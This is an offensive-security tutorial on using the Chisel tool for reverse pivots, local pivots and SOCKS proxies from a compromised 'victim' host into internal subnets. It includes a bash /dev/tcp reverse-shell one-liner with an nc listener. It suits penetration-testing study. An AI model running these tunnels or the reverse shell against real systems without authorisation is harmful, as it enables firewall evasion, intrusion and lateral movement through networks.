# Chisel Tunneling

- [Introduction](#ChiselTunneling-Introduction)
  - [Reverse Pivot Scenario](#ChiselTunneling-ReversePivotScenario)
    - [Steps Involved in creating a Reverse pivot.](#ChiselTunneling-StepsInvolvedincreatingaReversepivot.)
  - [Local Pivot Scenario](#ChiselTunneling-LocalPivotScenario)
    - [Steps Involved in creating a Local pivot.](#ChiselTunneling-StepsInvolvedincreatingaLocalpivot.)
  - [Creating socks proxy](#ChiselTunneling-Creatingsocksproxy)
    - [(OUTDATED) Steps Involved:](#ChiselTunneling-(OUTDATED)StepsInvolved:)
    - [(UPDATED) Steps Involved:](#ChiselTunneling-(UPDATED)StepsInvolved:)

# Introduction

Chisel is a fast TCP tunnel, transported over HTTP, secured via SSH. Single executable including both client and server. Written in Go (golang) chisel can be used to run on almost all hardware and operating systems. Chisel is mainly useful for passing through firewalls, though it can also be used to provide a secure endpoint into your network. Chisel achieves  higher performance.

Chisel tunneling is simply opposite to SSH tunneling wherein the attacker machine(Kali box) will act as a server and the victim machine (Target) will be the client.

Tool Location : <https://github.com/jpillora/chisel>

Notations Used:

- Server → Attacker Kali Machine
- Client → Target Victim Machine

## **Reverse Pivot Scenario**

In this scenario the server will listen for the incoming connection from the client. The client will connect to the server creating a chisel tunnel and subsequently will open a port on the server machine. Any traffic that is been directed to the port that is been opened on the server will travel through the chisel tunnel and will be directed to the desired port on the client.

For E.g, let us create a chisel server listening on port 8000. Let us create a chisel tunnel from the client and open port 8001 on the server and redirect the traffic that is received on this port to the client port 443. we could achieve the following scenario as below.

### Steps Involved in creating a Reverse pivot.

 Start the chisel server on port  8000 using the following command

**"chisel server -p 8000 -reverse"  → This implies run chisel binary in server mode on port 8000 on the server and "reverse" flag specifies to expect incoming connections from the client.**

**![](f889dfd8407c69879a64754f9b86afd0c576b32329605c699f5cd21129dd3d8e)**

On the client side execute the following command to create a reverse pivot.

**"chisel client 10.10.10.100:8000 R:8001:172.18.1.3:443" → This implies to first connect to the server listening on port 8000 using "chisel client 10.10.10.100:8000" and   "R:8001:172.18.1.3:443" implies opening port 8001 on server and redirect the traffic that is received via chisel tunnel to the client on port 443.**

**![](c0e6e8aa5d38747318de66c3463416d2b38d86a3239d7e7686d189c28c422bea)**

## **Local Pivot Scenario**

In this scenario we are opening a port on the client to listen for incoming connections from internal networks (for E.g, IT subnet) and forward the traffic (E.g, a reverse shell) via chisel tunnel to the server.

### Steps Involved in creating a Local pivot.

 Start the chisel server on port  8000 using the following command

**"chisel server -p 8000 -reverse"  → This implies run chisel binary in server mode on port 8000 on the server and "reverse" flag specifies to expect incoming connections from the client.**

**![](98e0145edfc3601098747b4d78bdaa6ee3e2f19d5cb24c3a55a8d0c5f617074a)**

On the client side execute the following command to create a Local pivot.

**Execute this on the client 172.18.1.3  → "chisel client 10.10.10.100:8000 443:127.0.0.1:8001" → This implies to first connect to the server listening on port 8000 using "chisel client 10.10.10.100:8000" and   "443:127.0.0.1:8001" implies opening port 8001 on server and redirect the incoming traffic that is received on client port 443 via chisel tunnel to the server.**

![](dcaed2fc515279e5709229071bd22435d35a8dfd0beb66f6577bdd6d75f441bf)

At this stage the client 172.18.1.3 is listening for incoming traffic on port 443. Once there is traffic on that port it will be redirected to the server on port 8001 (E.g, reverse shell).

Assuming the IT machine 173.19.1.3 is a Linux box and given that it can speak to client 172.18.1.3 via gateway we can send a reverse shell as follows,

- - **IT Machine → "bash -c "bash -i >&/dev/tcp/172.18.1.3/443 0>&1""**
  - **Kali Machine → nc -nlvp 8001 ( you got yourself a reverse shell)**

**Advanced Local Pivot Scenario:**

Imagine the same scenario above except you are interested to send traffic on to a different machine For E.g, as windows machine in a different subnet below.

![](1b52afa04043d8d5875bbe5bd6ed6062a8d475171fab818e11d991a27fab00f2)

In this scenario we be starting the server on port 8000 as above using **"chisel server -p 8000 -reverse".**

Now on client machine we modify the traffic receiving host using **"chisel client 10.10.10.100:8000 443:10.11.10.100:445" → here instead of using "127.0.0.1:8001" which would be attackers kali box, we are pivoting the traffic on to windows machine  via attackers kali box using "10.11.10.100:445".**

From the IT subnet client machine we are now capable of accessing the port 445 on windows box 10.11.10.100 via the created chisel tunnel.

**Full****Flow : 173.19.1.3** → **172.18.1.3:443 → kali proxy → 10.11.10.100:445**

## **Creating socks proxy**

Imagine a scenario where you are required to open a bunch of ports on your attacking machine to interact with different services on the victim machine. It is easy to get lost when there are a quite few number of ports. It is easier to send all the traffic  from your attacking box to the victim box and then route the traffic from there to internal network machines.

![](cefb77498011f966918ccdf1c1172ae77a78e889160fa0b18ab5c62228fff2ac)

Concept : We are going to send all the traffic from our attacker machine to the victim machine and then route the traffic to the internal subnets.

### (OUTDATED) Steps Involved:

1. create a chisel server on kali machine using "**chisel server -p 8000 -reverse**" .
2. Connect from victim machine to attacker's box using **"chisel client 10.10.10.100:8000 R:8001:172.18.1.13:1337"**
3. create a chisel server on the victim machine using **"chisel server -p 1337 --socks5"**
4. create a chisel client on the kali machine using **"chisel client 127.0.0.1:8001 socks"**
5. Now we can use tools like **"proxychains"** on your attacking machine to enumerate further.

### (UPDATED) Steps Involved:

1. On Kali, run "**chisel server -p 8000 --reverse**"
2. On the victim machine, run "**chisel client <kali ip>:8000 R:socks**"
   1. This will start a listener on Kali on port 1080 which is a SOCKS5 proxy through the Chisel client.
3. Ensure the default line "socks5 127.0.0.1 1080" is in the proxychains config on Kali.
4. Execute commands as desired with proxychains. i.e. "proxychains ftp 172.16.1.5".